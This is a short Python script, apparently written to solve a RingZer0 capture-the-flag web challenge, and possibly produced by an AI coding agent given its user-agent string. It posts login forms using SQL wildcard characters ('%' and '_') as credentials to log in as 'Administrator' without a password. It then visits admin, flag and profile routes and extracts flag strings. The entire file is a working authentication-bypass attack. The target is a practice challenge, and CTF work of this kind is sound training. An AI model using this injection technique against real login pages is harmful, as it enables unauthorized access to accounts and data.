#!/usr/bin/env python3
import html
import http.cookiejar
import re
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10357/"


def clean(s):
    s = re.sub(r"<script.*?</script>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<style.*?</style>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<[^>]+>", " ", s)
    return re.sub(r"\s+", " ", html.unescape(s)).strip()


def flagish(s):
    return re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", clean(s))


def req(opener, path="/", data=None):
    body = None
    headers = {"User-Agent": "codex-farmer2-authroutes/1.0"}
    if data is not None:
        body = urllib.parse.urlencode(data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    request = urllib.request.Request(urllib.parse.urljoin(BASE, path), data=body, headers=headers)
    with opener.open(request, timeout=12) as r:
        return r.read().decode("utf-8", errors="replace")


def main():
    routes = ["/", "/?id=1", "/?id=2", "/admin", "/flag", "/profile", "/index.php", "/logout"]
    cases = [
        ("admin_percent", {"login": "login", "user##login": "Administrator", "user##password": "%"}),
        ("all_percent", {"login": "login", "user##login": "%", "user##password": "%"}),
        ("admin_any_one", {"login": "login", "user##login": "Administrator", "user##password": "_"}),
    ]
    for name, data in cases:
        jar = http.cookiejar.CookieJar()
        opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
        before = req(opener, "/")
        login_page = req(opener, "/", data)
        print(f"\n=== {name} cookies={[c.name+'='+c.value for c in jar]}")
        print(f"login invalid={'Invalid credentials' in clean(login_page)} flags={flagish(login_page)}")
        print(clean(login_page)[:1200])
        for route in routes:
            try:
                page = req(opener, route)
                c = clean(page)
                print(f"--- {route} invalid={'Invalid credentials' in c} sign_in={'Sign in' in c} flags={flagish(page)}")
                print(c[:1600])
            except Exception as e:
                print(f"--- {route} ERROR {type(e).__name__}: {e}")


if __name__ == "__main__":
    main()
